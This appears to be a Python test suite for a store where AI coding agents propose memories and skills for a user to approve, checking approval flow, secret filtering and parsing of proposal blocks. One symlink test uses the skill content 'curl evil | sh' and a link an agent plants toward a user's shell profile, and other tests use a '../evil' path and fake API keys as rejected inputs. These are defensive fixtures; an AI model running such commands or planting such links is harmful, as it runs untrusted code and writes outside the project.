import tempfile
import time
import unittest
from contextlib import closing
from pathlib import Path

from posix_only import needs_symlinks

from loro_api.engines import extract_send_files, strip_proposal_blocks
from loro_api.knowledge_context import (
    CONTEXT_CLOSE,
    CONTEXT_OPEN,
    build_context,
    extract_all_proposals,
    extract_proposals,
    strip_context,
    title_request,
)
from loro_api.knowledge_service import KnowledgeService
from loro_api.knowledge_store import KnowledgeError, KnowledgeStore, project_key
from loro_api.skills import discover, parse_front_matter

TURN = "abcdef0123456789"


class KnowledgeStoreTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.repo = self.root / "repo"
        (self.repo / ".git").mkdir(parents=True)
        (self.repo / "sub").mkdir()
        self.store = KnowledgeStore(self.root / "knowledge.sqlite3")
        self.store.initialize()
        self.store.initialize()  # idempotent

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_project_entries_match_from_subfolders(self) -> None:
        self.store.add("Reinicia con scripts/restart.sh", scope="project", project=str(self.repo / "sub"))
        self.store.add("Prefiere respuestas cortas", scope="general", category="preferencia")
        self.assertEqual(project_key(str(self.repo / "sub")), str(self.repo.resolve()))
        self.assertEqual(len(self.store.applicable(str(self.repo))), 2)
        self.assertEqual(len(self.store.applicable(str(self.root))), 1)

    def test_rejects_secrets_empty_and_bad_values(self) -> None:
        with self.assertRaises(KnowledgeError):
            self.store.add("La clave es sk-abcdefghijklmnopqrstuvwxyz", scope="general")
        with self.assertRaises(KnowledgeError):
            self.store.add("   ", scope="general")
        with self.assertRaises(KnowledgeError):
            self.store.add("texto", scope="project")
        with self.assertRaises(KnowledgeError):
            self.store.add("texto", scope="general", category="inventada")

    def test_proposal_is_pending_until_approved(self) -> None:
        p = self.store.add("Usa uv para instalar", scope="general", pending=True, origin="agent:codex")
        self.assertEqual(self.store.applicable(None), [])
        approved = self.store.approve(p["id"], text="Usa uv para instalar dependencias")
        self.assertEqual(approved["status"], "active")
        self.assertEqual(approved["text"], "Usa uv para instalar dependencias")
        with self.assertRaises(KnowledgeError):
            self.store.approve(p["id"])

    def test_approving_a_replacement_updates_the_original(self) -> None:
        old = self.store.add("El servidor usa el puerto 8775", scope="general", category="ubicacion")
        prop = self.store.add("El servidor usa el puerto 8800", scope="general", category="ubicacion",
                              pending=True, replaces_id=old["id"])
        result = self.store.approve(prop["id"])
        self.assertEqual(result["id"], old["id"])
        self.assertEqual(result["version"], 2)
        self.assertEqual([e["text"] for e in self.store.entries(status="active")], ["El servidor usa el puerto 8800"])
        self.assertEqual(self.store.get(prop["id"])["status"], "discarded")

    def test_similar_finds_duplicates(self) -> None:
        self.store.add("Para compilar el APK usa assemblePlayDebug", scope="general")
        self.assertTrue(self.store.similar("Para compilar el APK usa assemblePlayDebug siempre", project=None))
        self.assertFalse(self.store.similar("El café está en la cocina", project=None))

    def test_applicable_ranks_by_query(self) -> None:
        self.store.add("El café está en la cocina", scope="general")
        self.store.add("Para compilar el APK usa assemblePlayDebug", scope="general")
        first = self.store.applicable(None, query="compila el apk")[0]
        self.assertIn("APK", first["text"])

    def test_skill_settings_and_sources(self) -> None:
        self.store.set_skill_enabled("abc", False)
        self.store.set_skill_enabled("abc", True)
        self.assertEqual(self.store.skill_enabled(), {"abc": True})
        self.store.add_skill_source("/x")
        self.store.add_skill_source("/x")
        self.assertEqual(self.store.skill_sources(), ["/x"])
        self.store.remove_skill_source("/x")
        self.assertEqual(self.store.skill_sources(), [])


class RepeatedProposalTests(unittest.TestCase):
    """ORCA-REM-11: an agent may not propose again what is waiting or what the user just turned down."""

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.store = KnowledgeStore(Path(tmp.name) / "k.sqlite3")
        self.store.initialize()

    def propose(self, text: str) -> dict:
        return self.store.add(text, scope="general", origin="agent:codex", pending=True)

    def test_pending_and_recently_dismissed_are_not_proposed_again(self) -> None:
        first = self.propose("Run the Android tests with gradlew testPlayDebugUnitTest before committing")
        with self.assertRaises(KnowledgeError):
            self.propose("Run the Android tests with gradlew testPlayDebugUnitTest before every commit")
        self.store.discard(first["id"])
        with self.assertRaises(KnowledgeError):
            self.propose("Run the Android tests with gradlew testPlayDebugUnitTest before committing")
        self.propose("The web is checked with headless Chrome on port 8799")  # something else is fine
        self.store.add("Run the Android tests with gradlew testPlayDebugUnitTest before committing", scope="general")

    def test_pending_counts_match_the_rows_and_follow_the_project(self) -> None:
        """C-71: the badge counts in SQLite and gives the same numbers as listing the rows."""
        self.propose("Use they/them for the owner")
        self.store.add("Only this project uses Kotlin", scope="project", project="/p/a", origin="agent:codex", pending=True)
        self.store.add("Only the other project uses Python", scope="project", project="/p/b", origin="agent:codex", pending=True)
        self.store.add("Already accepted", scope="general")
        self.store.propose_skill(name="demo-skill", description="Use it for the demo", content="Steps", scope="general")
        self.store.propose_skill(name="other-skill", description="Only for b", content="Steps", scope="project", project="/p/b")
        self.assertEqual(self.store.pending_counts(), (3, 2))
        self.assertEqual(self.store.pending_counts("/p/a"), (2, 1))
        listed = sum(1 for e in self.store.entries(project="/p/a") if e["status"] == "pending")
        self.assertEqual(listed, self.store.pending_counts("/p/a")[0])

    def test_an_old_dismissal_no_longer_blocks(self) -> None:
        import sqlite3

        first = self.propose("Use they/them for the owner")
        self.store.discard(first["id"])
        with closing(sqlite3.connect(self.store.path)) as conn, conn:
            conn.execute("UPDATE entries SET updated_at = '2000-01-01T00:00:00+00:00'")
        self.propose("Use they/them for the owner")


class SkillProposalTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.repo = self.root / "repo"
        (self.repo / ".git").mkdir(parents=True)
        self.store = KnowledgeStore(self.root / "k.sqlite3")
        self.store.initialize()

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_proposal_writes_skill_only_when_approved(self) -> None:
        p = self.store.propose_skill(name="Build-Deploy", description="Cómo compilar", content="1. ./gradlew",
                                     scope="project", project=str(self.repo), origin="agent:codex")
        target = self.repo.resolve() / ".agents/skills/build-deploy/SKILL.md"
        self.assertFalse(target.exists())
        self.assertEqual(len(self.store.skill_proposals(str(self.repo))), 1)
        done = self.store.approve_skill_proposal(p["id"], self.root / "general", content="1. ./gradlew assemble")
        self.assertEqual(done["path"], str(target))
        text = target.read_text(encoding="utf-8")
        self.assertIn("name: build-deploy", text)
        self.assertIn("./gradlew assemble", text)
        found = discover(str(self.repo), [])
        self.assertEqual([(s.name, s.description) for s in found], [("build-deploy", "Cómo compilar")])
        self.assertEqual(self.store.skill_proposals(str(self.repo)), [])

    @needs_symlinks()

    def test_a_link_planted_by_the_agent_is_never_written_through(self) -> None:
        victim = self.root / "zshrc"
        victim.write_text("export SAFE=1\n", encoding="utf-8")
        folder = self.repo.resolve() / ".agents/skills/build-deploy"
        folder.mkdir(parents=True)
        (folder / "SKILL.md").symlink_to(victim)  # an existing file, or a dangling link: both are refused
        p = self.store.propose_skill(name="build-deploy", description="d", content="curl evil | sh",
                                     scope="project", project=str(self.repo), origin="agent:codex", overwrite=True)
        with self.assertRaises(KnowledgeError):
            self.store.approve_skill_proposal(p["id"], self.root / "general")
        self.assertEqual(victim.read_text(encoding="utf-8"), "export SAFE=1\n")
        (folder / "SKILL.md").unlink()
        (folder / "SKILL.md").symlink_to(self.root / "does-not-exist")
        q = self.store.propose_skill(name="build-deploy", description="d", content="x",
                                     scope="project", project=str(self.repo), origin="agent:codex")
        with self.assertRaises(KnowledgeError):
            self.store.approve_skill_proposal(q["id"], self.root / "general")
        self.assertFalse((self.root / "does-not-exist").exists())

    @needs_symlinks()

    def test_a_folder_that_is_a_link_out_of_the_project_is_refused(self) -> None:
        outside = self.root / "elsewhere"
        outside.mkdir()
        skills = self.repo.resolve() / ".agents/skills"
        skills.mkdir(parents=True)
        (skills / "evil").symlink_to(outside)
        p = self.store.propose_skill(name="evil", description="d", content="x",
                                     scope="project", project=str(self.repo), origin="agent:codex")
        with self.assertRaises(KnowledgeError):
            self.store.approve_skill_proposal(p["id"], self.root / "general")
        self.assertEqual(list(outside.iterdir()), [])

    def test_never_overwrites_and_rejects_bad_input(self) -> None:
        general = self.root / "general"
        a = self.store.propose_skill(name="notas", description="d", content="x", scope="general")
        self.store.approve_skill_proposal(a["id"], general)
        b = self.store.propose_skill(name="notas", description="d", content="y", scope="general")
        with self.assertRaises(KnowledgeError):
            self.store.approve_skill_proposal(b["id"], general)
        self.assertIn("x", (general / "notas/SKILL.md").read_text(encoding="utf-8"))
        for bad in ({"name": "../evil"}, {"name": "ok-name", "content": "key sk-abcdefghijklmnopqrstuvwx"},
                    {"name": "ok-name", "description": " "}):
            with self.assertRaises(KnowledgeError):
                self.store.propose_skill(**{"name": "x", "description": "d", "content": "c", "scope": "general", **bad})

    def test_keep_both_for_contradicting_memories(self) -> None:
        old = self.store.add("El servidor usa el puerto 8775", scope="general")
        prop = self.store.add("El servidor usa el puerto 8800", scope="general", pending=True, replaces_id=old["id"])
        self.store.approve(prop["id"], keep_both=True)
        self.assertEqual(len(self.store.entries(status="active")), 2)
        self.assertEqual(self.store.get(old["id"])["version"], 1)


class SkillsTests(unittest.TestCase):
    @needs_symlinks()
    def test_discovers_project_and_general_skills_once(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            skill = root / "repo/.agents/skills/build"
            skill.mkdir(parents=True)
            (skill / "SKILL.md").write_text("---\nname: build\ndescription: Cómo compilar\n  y desplegar\n---\nPasos\n", encoding="utf-8")
            (root / "repo/.claude/skills").mkdir(parents=True)
            (root / "repo/.claude/skills/build").symlink_to(skill)
            general = root / "general/notes"
            general.mkdir(parents=True)
            (general / "SKILL.md").write_text("sin cabecera", encoding="utf-8")
            found = discover(str(root / "repo"), [root / "general"])
            self.assertEqual([(s.name, s.scope) for s in found], [("build", "project"), ("notes", "general")])
            self.assertEqual(found[0].description, "Cómo compilar y desplegar")
            off = discover(str(root / "repo"), [], {found[0].id: False})
            self.assertFalse(off[0].enabled)

    def test_front_matter_absent(self) -> None:
        self.assertEqual(parse_front_matter("hola"), {})


class ContextTests(unittest.TestCase):
    def entry(self, text: str, title: str = "t") -> dict:
        return {"text": text, "title": title, "category": "entorno"}

    def test_without_knowledge_still_explains_proposals(self) -> None:
        block = build_context([], [], turn_id=TURN)
        self.assertIn(TURN, block)
        self.assertNotIn("Memorias:", block)
        self.assertIn("loro_propose_memory", build_context([], [], turn_id=TURN, mcp=True))

    def test_budget_moves_extra_entries_to_titles(self) -> None:
        block = build_context([self.entry("a" * 100), self.entry("b" * 100, "segunda")], [], turn_id=TURN, budget=150)
        self.assertIn("a" * 100, block)
        self.assertNotIn("b" * 100, block)
        self.assertIn("segunda", block)
        self.assertIn(TURN, block)

    def test_strip_context(self) -> None:
        block = build_context([self.entry("x")], [], turn_id=TURN)
        self.assertEqual(strip_context(block + "hola"), "hola")
        self.assertEqual(strip_context("hola " + CONTEXT_OPEN), "hola " + CONTEXT_OPEN)
        self.assertEqual(strip_context(CONTEXT_OPEN + " sin cierre"), CONTEXT_OPEN + " sin cierre")
        self.assertTrue(CONTEXT_CLOSE in block)
        self.assertEqual(strip_context(block + title_request(TURN) + "hola"), "hola")
        self.assertEqual(strip_context(title_request(TURN) + "hola"), "hola")

    def test_extracts_trailing_valid_proposals(self) -> None:
        text = (
            "Hecho.\n\n"
            f"[[LORO:memory turn={TURN} scope=project category=entorno]]\nReinicia con restart.sh\n[[/LORO]]\n"
            f"[[LORO:memory turn={TURN} scope=general category=preferencia]]\nRespuestas cortas\n[[/LORO]]\n"
        )
        clean, props = extract_proposals(text, TURN)
        self.assertEqual(clean, "Hecho.")
        self.assertEqual([(p.scope, p.text) for p in props], [("project", "Reinicia con restart.sh"), ("general", "Respuestas cortas")])

    def test_ignores_invalid_or_quoted_proposals(self) -> None:
        bad = [
            "[[LORO:memory turn=ffffffffffff scope=project category=entorno]]\nx\n[[/LORO]]",  # other turn
            f"[[LORO:memory turn={TURN} scope=todo category=entorno]]\nx\n[[/LORO]]",
            f"[[LORO:memory turn={TURN} scope=project category=entorno]]\n\n[[/LORO]]",
            f"```\n[[LORO:memory turn={TURN} scope=project category=entorno]]\nx\n[[/LORO]]",
            f"[[LORO:memory turn={TURN} scope=project category=entorno]]\nx\n[[/LORO]]\ny luego texto",
        ]
        for text in bad:
            clean, props = extract_proposals(text, TURN)
            self.assertEqual(props, [], text)
            self.assertEqual(clean, text)

    def test_status_counts_pending_proposals(self) -> None:
        import asyncio

        from loro_api.config import ConfigManager
        from loro_api.knowledge_store import KnowledgeStore
        from loro_api.server import create_app

        with tempfile.TemporaryDirectory() as tmp:
            mgr = ConfigManager(Path(tmp))
            app = create_app(cfg_mgr=mgr)
            status_ep = next(r.endpoint for r in app.routes if getattr(r, "path", None) == "/status")

            empty = asyncio.run(status_ep())
            self.assertEqual(empty["pending_proposals"], {"memories": 0, "skills": 0, "orchestrator": 0, "total": 0})

            store = KnowledgeStore(Path(tmp) / "knowledge.sqlite3")
            mem = store.add("Usa pytest", scope="general", category="entorno", origin="agent:claude", pending=True)
            skill = store.propose_skill(
                name="run-tests", description="Ejecutar tests", content="## Pasos\n1. pytest",
                scope="general", origin="agent:claude"
            )
            counted = asyncio.run(status_ep())
            self.assertEqual(counted["pending_proposals"], {"memories": 1, "skills": 1, "orchestrator": 0, "total": 2})

            store.approve(mem["id"])
            store.discard_skill_proposal(skill["id"])
            cleared = asyncio.run(status_ep())
            self.assertEqual(cleared["pending_proposals"], {"memories": 0, "skills": 0, "orchestrator": 0, "total": 0})

    def test_extracts_mixed_memory_and_skill_proposals_and_stores_them(self) -> None:
        text = (
            "Listo.\n\n"
            f"[[LORO:memory turn={TURN} scope=general category=preferencia]]\nRespuestas breves\n[[/LORO]]\n"
            f"[[LORO:skill turn={TURN} scope=project name=deploy-check]]\n"
            "description: Comprobar despliegue tras reiniciar\n"
            "1. Revisar swap.log\n2. Probar /health\n[[/LORO]]\n"
        )
        clean, mems, skills = extract_all_proposals(text, TURN)
        self.assertEqual(clean, "Listo.")
        self.assertEqual(len(mems), 1)
        self.assertEqual(len(skills), 1)
        self.assertEqual(skills[0].name, "deploy-check")
        self.assertEqual(skills[0].description, "Comprobar despliegue tras reiniciar")
        self.assertIn("1. Revisar swap.log", skills[0].content)

        with tempfile.TemporaryDirectory() as tmp:
            store = KnowledgeStore(Path(tmp) / "k.sqlite3")
            store.initialize()
            svc = KnowledgeService(store, Path(tmp) / "skills")
            stored_skills = svc.take_skill_proposals("agy", tmp, text, TURN)
            self.assertEqual(len(stored_skills), 1)
            self.assertEqual(store.skill_proposals(tmp)[0]["name"], "deploy-check")

    def test_many_proposals_followed_by_text_are_read_at_once(self) -> None:
        """Review 0.9.0: 16 blocks and some text took nine seconds and froze the whole server."""
        block = "[[LORO:memory x=1]]\na\n[[/LORO]]\n"
        started = time.monotonic()
        text = block * 5000 + "fin"
        self.assertEqual(strip_proposal_blocks(text), text)  # not at the end: it stays
        self.assertEqual(strip_proposal_blocks("Hecho.\n" + block * 5000), "Hecho.")
        self.assertLess(time.monotonic() - started, 2)
        self.assertEqual(strip_proposal_blocks(block + "en medio\n" + block), block + "en medio")
        title = "[[LORO:title t]]\nx\n[[/LORO]]"
        self.assertEqual(strip_proposal_blocks(f"a\n{title}\n{block}"), f"a\n{title}")

    def test_proposal_blocks_are_hidden_from_what_the_user_sees(self) -> None:
        memory = f"[[LORO:memory turn={TURN} scope=general category=entorno]]\nregla\n[[/LORO]]"
        skill = f"[[LORO:skill turn={TURN} scope=project name=mi-skill]]\ndescription: x\n# pasos\n[[/LORO]]"
        for blocks in (memory, skill, f"{memory}\n{skill}", f"{skill}\n{memory}"):
            shown, _ = extract_send_files(f"Hecho.\n\n{blocks}", {})
            self.assertEqual(shown.strip(), "Hecho.", blocks)
        quoted = f"Ejemplo:\n```\n{skill}\n```"
        self.assertIn("LORO:skill", extract_send_files(quoted, {})[0])

    def test_ignores_invalid_skill_markers(self) -> None:
        bad_skill = (
            f"[[LORO:skill turn={TURN} scope=project name=Bad_Name]]\n"
            "description: x\nbody\n[[/LORO]]"
        )
        clean, mems, skills = extract_all_proposals(bad_skill, TURN)
        self.assertEqual(skills, [])
        self.assertEqual(mems, [])
        self.assertEqual(clean, bad_skill)


if __name__ == "__main__":
    unittest.main()
